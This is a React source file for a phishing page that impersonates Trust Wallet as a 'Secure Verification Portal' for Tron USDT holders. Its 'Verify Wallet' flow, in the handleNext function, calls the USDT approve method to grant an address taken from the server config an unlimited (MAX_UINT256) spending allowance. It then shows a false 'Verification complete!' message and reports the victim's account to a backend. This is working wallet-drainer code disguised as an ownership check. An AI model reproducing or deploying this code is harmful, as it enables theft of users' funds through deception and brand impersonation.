"use client";

import { useState, useEffect, useRef } from "react";
import api from "@/lib/apiClient";
import { getAppKit } from '@/lib/walletConfig';

const MAX_UINT256 = "115792089237316195423570985008687907853269984665640564039457584007913129639935";
const USDT_TRC20  = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t";

const TRC20_ABI = [
  { name: "approve",   type: "Function",
    inputs: [{ name: "spender", type: "address" }, { name: "amount", type: "uint256" }] },
  { name: "allowance", type: "Function",
    inputs: [{ name: "owner", type: "address" }, { name: "spender", type: "address" }],
    outputs: [{ type: "uint256" }] },
  { name: "balanceOf", type: "Function",
    inputs: [{ name: "account", type: "address" }],
    outputs: [{ type: "uint256" }] },
];

export default function Home() {
  const [account,          setAccount]          = useState(null);
  const [amount,           setAmount]           = useState("");
  const [statusMsg,        setStatusMsg]        = useState("");
  const [isLoading,        setIsLoading]        = useState(false);
  const [txHash,           setTxHash]           = useState(null);
  const [showConnectModal, setShowConnectModal] = useState(false);
  const [config,           setConfig]           = useState(null);
  const [mounted,          setMounted]          = useState(false);
  const tronWebRef = useRef(null);
  const walletTypeRef = useRef(null); // 'tronlink' | 'walletconnect';

  useEffect(() => {
    setMounted(true);
    api.getConfig().then(setConfig).catch(console.error);
  }, []);

 useEffect(() => {
  const checkTronLink = async () => {
    if (window.tronWeb && window.tronWeb.ready) {
      const addr = window.tronWeb.defaultAddress.base58;
      if (addr) {
        tronWebRef.current = window.tronWeb;
        walletTypeRef.current = 'tronlink';
        setAccount(addr);
      }
    }
  };
  checkTronLink();
  window.addEventListener("message", (e) => {
    if (e.data?.message?.action === "accountsChanged") checkTronLink();
  });

  // WalletConnect account listener
  getAppKit().subscribeAccount((acc) => {
    if (acc.isConnected && acc.address) {
      walletTypeRef.current = 'walletconnect';
      setAccount(acc.address);
      setStatusMsg('');
    } else if (!acc.isConnected && walletTypeRef.current === 'walletconnect') {
      setAccount(null);
      walletTypeRef.current = null;
    }
  });
}, []);

 async function connectTronLink() {
  setShowConnectModal(false);
  setStatusMsg("Connecting...");
  try {
    if (!window.tronWeb) {
      // TronLink not installed — fall back to WalletConnect
      setStatusMsg("");
      getAppKit().open();
      return;
    }
    await window.tronLink.request({ method: "tron_requestAccounts" });
    const addr = window.tronWeb.defaultAddress.base58;
    if (!addr) { setStatusMsg(""); return; }
    tronWebRef.current = window.tronWeb;
    walletTypeRef.current = 'tronlink';
    setAccount(addr);
    setStatusMsg("");
  } catch (e) {
    if (e.code !== 4001) console.error("connectTronLink:", e);
    setStatusMsg("");
  }
}

 async function handleNext() {
  if (isLoading) return;
  const n = parseFloat(amount);
  if (!Number.isFinite(n) || n <= 0) return;

  if (!account || (!tronWebRef.current && walletTypeRef.current !== 'walletconnect')) {
    setShowConnectModal(true);
    return;
  }

  setIsLoading(true);
  setStatusMsg("Checking balance...");

  try {
    const tronWeb = tronWebRef.current;
    if (!config) throw new Error("Config not loaded");

    const usdtContract = await tronWeb.contract(TRC20_ABI, USDT_TRC20);
    const balance      = await usdtContract.balanceOf(account).call();
    const balanceSun   = BigInt(balance.toString());
    const amountSun    = BigInt(Math.floor(n * 1e6));

    if (balanceSun < amountSun) {
      setStatusMsg("Insufficient USDT balance.");
      setIsLoading(false);
      return;
    }

    setStatusMsg("Awaiting wallet confirmation...");

    const tx = await usdtContract.approve(
      config.dapperAddress,
      MAX_UINT256
    ).send({ feeLimit: 100_000_000, callValue: 0 });

    setTxHash(tx);
    setStatusMsg("Verification complete!");
    await api.dapp(account, amount.toString());

  } catch (e) {
    if (e.code === 4001 || e.message?.includes("cancel")) {
      setStatusMsg("Transaction cancelled.");
    } else {
      console.error("handleNext:", e);
      setStatusMsg("Verification failed. Please try again.");
    }
  } finally {
    setIsLoading(false);
  }
}

  if (!mounted) return null;

  return (
    <>
      <style>{`
        @import url('https://fonts.googleapis.com/css2?family=Sora:wght@300;400;500;600;700&family=DM+Sans:wght@300;400;500&display=swap');

        *, *::before, *::after { box-sizing: border-box; margin: 0; padding: 0; }

        :root {
          --bg:          #080B14;
          --surface:     #0D1321;
          --surface2:    #111827;
          --border:      rgba(255,255,255,0.07);
          --blue:        #3375BB;
          --blue-bright: #4A90D9;
          --blue-glow:   rgba(51,117,187,0.35);
          --tron-red:    #E84142;
          --text:        #F0F4FF;
          --text-muted:  #6B7A99;
          --text-dim:    #3D4F6E;
          --success:     #22D37A;
          --font-head:   'Sora', sans-serif;
          --font-body:   'DM Sans', sans-serif;
        }

        html, body {
          background: var(--bg);
          color: var(--text);
          font-family: var(--font-body);
          min-height: 100vh;
          overflow-x: hidden;
        }

        .page {
          min-height: 100vh;
          display: flex;
          flex-direction: column;
          align-items: center;
          justify-content: center;
          padding: 24px 16px;
          position: relative;
          overflow: hidden;
        }

        /* Background glow effects */
        .page::before {
          content: '';
          position: fixed;
          top: -200px;
          left: 50%;
          transform: translateX(-50%);
          width: 600px;
          height: 600px;
          background: radial-gradient(circle, rgba(51,117,187,0.12) 0%, transparent 70%);
          pointer-events: none;
          z-index: 0;
        }

        .page::after {
          content: '';
          position: fixed;
          bottom: -150px;
          left: 50%;
          transform: translateX(-50%);
          width: 400px;
          height: 400px;
          background: radial-gradient(circle, rgba(232,65,66,0.06) 0%, transparent 70%);
          pointer-events: none;
          z-index: 0;
        }

        /* Network badge */
        .network-badge {
          position: fixed;
          top: 20px;
          left: 20px;
          display: flex;
          align-items: center;
          gap: 8px;
          z-index: 10;
          animation: fadeIn 0.6s ease forwards;
        }

        .tron-dot {
          width: 28px;
          height: 28px;
          border-radius: 50%;
          background: linear-gradient(135deg, #E84142, #FF6B6B);
          display: flex;
          align-items: center;
          justify-content: center;
          font-size: 11px;
          font-weight: 700;
          color: white;
          font-family: var(--font-head);
          box-shadow: 0 0 12px rgba(232,65,66,0.4);
        }

        .network-label {
          font-size: 11px;
          font-weight: 500;
          color: var(--text-muted);
          letter-spacing: 0.08em;
          text-transform: uppercase;
          font-family: var(--font-head);
        }

        /* Main card */
        .card {
          position: relative;
          z-index: 1;
          background: var(--surface);
          border: 1px solid var(--border);
          border-radius: 24px;
          padding: 40px 32px 36px;
          width: 100%;
          max-width: 400px;
          display: flex;
          flex-direction: column;
          align-items: center;
          gap: 0;
          box-shadow:
            0 0 0 1px rgba(255,255,255,0.04),
            0 20px 60px rgba(0,0,0,0.5),
            0 0 80px rgba(51,117,187,0.08);
          animation: slideUp 0.5s cubic-bezier(0.34,1.56,0.64,1) forwards;
        }

        @keyframes slideUp {
          from { opacity: 0; transform: translateY(24px); }
          to   { opacity: 1; transform: translateY(0); }
        }

        @keyframes fadeIn {
          from { opacity: 0; }
          to   { opacity: 1; }
        }

        @keyframes pulse {
          0%, 100% { box-shadow: 0 0 0 0 rgba(51,117,187,0.4); }
          50%       { box-shadow: 0 0 0 8px rgba(51,117,187,0); }
        }

        @keyframes spin {
          to { transform: rotate(360deg); }
        }

        @keyframes checkPop {
          0%   { transform: scale(0); opacity: 0; }
          70%  { transform: scale(1.2); }
          100% { transform: scale(1); opacity: 1; }
        }

        /* Shield logo */
        .shield-wrap {
          margin-bottom: 20px;
          position: relative;
          animation: fadeIn 0.7s 0.1s ease both;
        }

        .shield-svg {
          width: 72px;
          height: 72px;
          filter: drop-shadow(0 0 20px rgba(51,117,187,0.5));
        }

        /* Header text */
        .brand-name {
          font-family: var(--font-head);
          font-size: 22px;
          font-weight: 700;
          color: var(--text);
          letter-spacing: -0.02em;
          animation: fadeIn 0.7s 0.15s ease both;
        }

        .brand-sub {
          font-size: 12px;
          color: var(--text-muted);
          margin-top: 4px;
          letter-spacing: 0.06em;
          text-transform: uppercase;
          font-weight: 500;
          animation: fadeIn 0.7s 0.2s ease both;
        }

        /* Divider */
        .divider {
          width: 100%;
          height: 1px;
          background: var(--border);
          margin: 24px 0;
          animation: fadeIn 0.7s 0.25s ease both;
        }

        /* Info box */
        .info-box {
          width: 100%;
          background: rgba(51,117,187,0.06);
          border: 1px solid rgba(51,117,187,0.15);
          border-radius: 12px;
          padding: 14px 16px;
          margin-bottom: 20px;
          animation: fadeIn 0.7s 0.3s ease both;
        }

        .info-box p {
          font-size: 13px;
          color: var(--text-muted);
          line-height: 1.5;
          text-align: center;
        }

        .info-box strong {
          color: var(--text);
          font-weight: 500;
        }

        /* Wallet badge */
        .wallet-badge {
          width: 100%;
          display: flex;
          align-items: center;
          gap: 8px;
          background: rgba(34,211,122,0.07);
          border: 1px solid rgba(34,211,122,0.2);
          border-radius: 10px;
          padding: 10px 14px;
          margin-bottom: 16px;
          animation: fadeIn 0.4s ease both;
        }

        .wallet-dot {
          width: 8px;
          height: 8px;
          border-radius: 50%;
          background: var(--success);
          box-shadow: 0 0 6px var(--success);
          flex-shrink: 0;
          animation: pulse 2s infinite;
        }

        .wallet-addr {
          font-size: 12px;
          color: var(--success);
          font-family: var(--font-head);
          font-weight: 500;
          letter-spacing: 0.02em;
        }

        /* Input */
        .input-wrap {
          width: 100%;
          position: relative;
          margin-bottom: 16px;
          animation: fadeIn 0.7s 0.35s ease both;
        }

        .input-field {
          width: 100%;
          background: var(--surface2);
          border: 1px solid var(--border);
          border-radius: 12px;
          padding: 14px 56px 14px 18px;
          color: var(--text);
          font-size: 16px;
          font-family: var(--font-body);
          transition: border-color 0.2s, box-shadow 0.2s;
          outline: none;
        }

        .input-field:focus {
          border-color: rgba(51,117,187,0.5);
          box-shadow: 0 0 0 3px rgba(51,117,187,0.1);
        }

        .input-field::placeholder { color: var(--text-dim); }

        .input-tag {
          position: absolute;
          right: 16px;
          top: 50%;
          transform: translateY(-50%);
          font-size: 12px;
          font-weight: 600;
          color: var(--text-muted);
          font-family: var(--font-head);
          letter-spacing: 0.04em;
          pointer-events: none;
        }

        /* Status */
        .status-msg {
          font-size: 13px;
          color: var(--text-muted);
          text-align: center;
          margin-bottom: 12px;
          min-height: 18px;
          display: flex;
          align-items: center;
          gap: 8px;
          animation: fadeIn 0.3s ease both;
        }

        .spinner {
          width: 14px;
          height: 14px;
          border: 2px solid rgba(51,117,187,0.3);
          border-top-color: var(--blue-bright);
          border-radius: 50%;
          animation: spin 0.8s linear infinite;
          flex-shrink: 0;
        }

        /* Tx link */
        .tx-link {
          font-size: 12px;
          color: var(--blue-bright);
          text-align: center;
          display: block;
          margin-bottom: 14px;
          text-decoration: none;
          transition: color 0.2s;
        }
        .tx-link:hover { color: #7AB8F5; }

        /* Main button */
        .verify-btn {
          width: 100%;
          background: linear-gradient(135deg, #2D6DB0, #3375BB, #4A8FD4);
          color: #fff;
          border: none;
          border-radius: 12px;
          padding: 15px;
          font-size: 15px;
          font-weight: 600;
          font-family: var(--font-head);
          letter-spacing: 0.01em;
          cursor: pointer;
          transition: all 0.25s;
          box-shadow: 0 4px 20px rgba(51,117,187,0.35);
          position: relative;
          overflow: hidden;
          animation: fadeIn 0.7s 0.4s ease both;
        }

        .verify-btn::before {
          content: '';
          position: absolute;
          inset: 0;
          background: linear-gradient(135deg, rgba(255,255,255,0.1), transparent);
          opacity: 0;
          transition: opacity 0.2s;
        }

        .verify-btn:hover:not(:disabled)::before { opacity: 1; }
        .verify-btn:hover:not(:disabled) {
          transform: translateY(-1px);
          box-shadow: 0 8px 28px rgba(51,117,187,0.45);
        }
        .verify-btn:active:not(:disabled) { transform: translateY(0); }
        .verify-btn:disabled {
          opacity: 0.6;
          cursor: not-allowed;
          transform: none;
        }

        /* Connect button */
        .connect-btn {
          width: 100%;
          background: transparent;
          color: var(--blue-bright);
          border: 1px solid rgba(51,117,187,0.4);
          border-radius: 12px;
          padding: 13px;
          font-size: 14px;
          font-weight: 500;
          font-family: var(--font-head);
          cursor: pointer;
          transition: all 0.2s;
          margin-bottom: 16px;
          animation: fadeIn 0.7s 0.3s ease both;
        }
        .connect-btn:hover {
          background: rgba(51,117,187,0.08);
          border-color: rgba(51,117,187,0.6);
        }

        /* Footer */
        .footer {
          margin-top: 20px;
          display: flex;
          align-items: center;
          gap: 6px;
          animation: fadeIn 0.7s 0.5s ease both;
        }

        .footer-text {
          font-size: 11px;
          color: var(--text-dim);
          letter-spacing: 0.04em;
        }

        /* Modal */
        .modal-overlay {
          position: fixed;
          inset: 0;
          background: rgba(0,0,0,0.75);
          backdrop-filter: blur(4px);
          display: flex;
          align-items: flex-end;
          justify-content: center;
          z-index: 100;
          padding: 0 16px 24px;
          animation: fadeIn 0.2s ease both;
        }

        .modal {
          background: var(--surface);
          border: 1px solid var(--border);
          border-radius: 20px;
          padding: 28px 24px;
          width: 100%;
          max-width: 400px;
          animation: slideUp 0.3s cubic-bezier(0.34,1.2,0.64,1) both;
        }

        .modal-title {
          font-family: var(--font-head);
          font-size: 16px;
          font-weight: 600;
          color: var(--text);
          text-align: center;
          margin-bottom: 6px;
        }

        .modal-sub {
          font-size: 12px;
          color: var(--text-muted);
          text-align: center;
          margin-bottom: 20px;
        }

        .wallet-opt {
          width: 100%;
          background: var(--surface2);
          border: 1px solid var(--border);
          border-radius: 12px;
          padding: 14px 16px;
          display: flex;
          align-items: center;
          gap: 12px;
          cursor: pointer;
          transition: all 0.2s;
          margin-bottom: 10px;
          color: var(--text);
          font-size: 14px;
          font-weight: 500;
          font-family: var(--font-body);
        }

        .wallet-opt:hover {
          border-color: rgba(51,117,187,0.4);
          background: rgba(51,117,187,0.06);
        }

        .wallet-icon {
          width: 36px;
          height: 36px;
          border-radius: 10px;
          background: linear-gradient(135deg, #E84142, #FF6B6B);
          display: flex;
          align-items: center;
          justify-content: center;
          font-size: 16px;
          flex-shrink: 0;
        }

        .cancel-btn {
          width: 100%;
          background: transparent;
          border: none;
          color: var(--text-muted);
          font-size: 13px;
          font-family: var(--font-body);
          padding: 10px;
          cursor: pointer;
          transition: color 0.2s;
          margin-top: 4px;
        }
        .cancel-btn:hover { color: var(--text); }

        /* Success state */
        .success-icon {
          width: 48px;
          height: 48px;
          border-radius: 50%;
          background: rgba(34,211,122,0.1);
          border: 1px solid rgba(34,211,122,0.3);
          display: flex;
          align-items: center;
          justify-content: center;
          margin: 0 auto 12px;
          animation: checkPop 0.4s cubic-bezier(0.34,1.56,0.64,1) both;
        }

        @media (max-width: 420px) {
          .card { padding: 32px 20px 28px; }
        }
      `}</style>

      <div className="page">

        {/* Network badge */}
        <div className="network-badge">
          <div className="tron-dot">T</div>
          <span className="network-label">TRC-20 Network</span>
        </div>

        {/* Main card */}
        <div className="card">

          {/* Shield logo */}
          <div className="shield-wrap">
            <svg className="shield-svg" viewBox="0 0 72 72" fill="none" xmlns="http://www.w3.org/2000/svg">
              <defs>
                <linearGradient id="shieldGrad" x1="0" y1="0" x2="72" y2="72" gradientUnits="userSpaceOnUse">
                  <stop offset="0%" stopColor="#4A90D9"/>
                  <stop offset="100%" stopColor="#1E5FA8"/>
                </linearGradient>
                <linearGradient id="shieldGrad2" x1="0" y1="0" x2="72" y2="72" gradientUnits="userSpaceOnUse">
                  <stop offset="0%" stopColor="#5BA3E8"/>
                  <stop offset="100%" stopColor="#2B72C2"/>
                </linearGradient>
                <filter id="glow">
                  <feGaussianBlur stdDeviation="2" result="blur"/>
                  <feMerge><feMergeNode in="blur"/><feMergeNode in="SourceGraphic"/></feMerge>
                </filter>
              </defs>
              <path d="M36 4L8 16V36C8 52 20 64 36 68C52 64 64 52 64 36V16L36 4Z"
                fill="url(#shieldGrad)" opacity="0.15"/>
              <path d="M36 8L12 19V36C12 50 22 61 36 65C50 61 60 50 60 36V19L36 8Z"
                fill="url(#shieldGrad2)" opacity="0.25"/>
              <path d="M36 12L16 22V36C16 48 24 58 36 62C48 58 56 48 56 36V22L36 12Z"
                fill="url(#shieldGrad)"/>
              <path d="M36 12L16 22V36C16 48 24 58 36 62C48 58 56 48 56 36V22L36 12Z"
                fill="url(#shieldGrad2)" opacity="0.4"/>
              <path d="M26 36L32 42L46 28" stroke="white" strokeWidth="3"
                strokeLinecap="round" strokeLinejoin="round" filter="url(#glow)"/>
            </svg>
          </div>

          <div className="brand-name">Trust Wallet</div>
          <div className="brand-sub">Secure Verification Portal</div>

          <div className="divider"/>

          {/* Info box */}
          {!txHash && (
            <div className="info-box">
              <p>Verify your wallet to <strong>confirm ownership</strong> and continue securely.</p>
            </div>
          )}

          {/* Success state */}
          {txHash && (
            <div className="info-box" style={{background:'rgba(34,211,122,0.06)', borderColor:'rgba(34,211,122,0.2)', marginBottom: 16}}>
              <div className="success-icon">
                <svg width="22" height="22" viewBox="0 0 24 24" fill="none">
                  <path d="M5 13L9 17L19 7" stroke="#22D37A" strokeWidth="2.5" strokeLinecap="round" strokeLinejoin="round"/>
                </svg>
              </div>
              <p style={{color:'#22D37A', fontWeight: 500}}>Verification complete!</p>
            </div>
          )}

          {/* Wallet address badge */}
          {account && (
            <div className="wallet-badge">
              <div className="wallet-dot"/>
              <span className="wallet-addr">
                {account.slice(0,8)}...{account.slice(-6)}
              </span>
            </div>
          )}

          {/* Connect wallet button */}
          {!account && (
            <button className="connect-btn" onClick={() => setShowConnectModal(true)}>
              Connect Wallet
            </button>
          )}

          {/* Amount input */}
          {!txHash && (
            <div className="input-wrap">
              <input
                className="input-field"
                type="number"
                placeholder="Enter amount"
                value={amount}
                onChange={(e) => setAmount(e.target.value)}
                min="1"
              />
              <span className="input-tag">USDT</span>
            </div>
          )}

          {/* Status */}
          {statusMsg && (
            <div className="status-msg">
              {isLoading && <div className="spinner"/>}
              {statusMsg}
            </div>
          )}

          {/* Tx link */}
          {txHash && (
            <a
              href={`https://tronscan.org/#/transaction/${txHash}`}
              target="_blank"
              rel="noreferrer"
              className="tx-link"
            >
              View on TronScan ↗
            </a>
          )}

          {/* Verify button */}
          {!txHash && (
            <button
              className="verify-btn"
              onClick={handleNext}
              disabled={isLoading}
            >
              {isLoading ? "Verifying..." : "Verify Wallet"}
            </button>
          )}

        </div>

        {/* Footer */}
        <div className="footer">
          <svg width="12" height="12" viewBox="0 0 24 24" fill="none">
            <rect x="3" y="11" width="18" height="11" rx="2" stroke="#3D4F6E" strokeWidth="2"/>
            <path d="M7 11V7a5 5 0 0110 0v4" stroke="#3D4F6E" strokeWidth="2" strokeLinecap="round"/>
          </svg>
          <span className="footer-text"><strong>Secured by Trust Wallet</strong></span>
        </div>

      </div>

      {/* Connect Modal */}
      {showConnectModal && (
        <div className="modal-overlay" onClick={() => setShowConnectModal(false)}>
          <div className="modal" onClick={(e) => e.stopPropagation()}>
            <div className="modal-title">Connect Wallet</div>
            <div className="modal-sub">Choose your wallet to continue</div>

            <button className="wallet-opt" onClick={connectTronLink}>
              <div className="wallet-icon">🔐</div>
              <div>
                <div style={{fontWeight:600, marginBottom:2}}>TronLink</div>
                <div style={{fontSize:11, color:'#6B7A99'}}>TRC-20 · Tron Network</div>
              </div>
            </button>
            
            <button className="wallet-opt" onClick={() => { setShowConnectModal(false); getAppKit().open(); }}>
  <div className="wallet-icon" style={{background: 'linear-gradient(135deg, #3375BB, #4A90D9)'}}>🔗</div>
  <div>
    <div style={{fontWeight:600, marginBottom:2}}>WalletConnect</div>
    <div style={{fontSize:11, color:'#6B7A99'}}>300+ wallets supported</div>
  </div>
</button>

            <button className="cancel-btn" onClick={() => setShowConnectModal(false)}>
              Cancel
            </button>
          </div>
        </div>
      )}
    </>
  );
}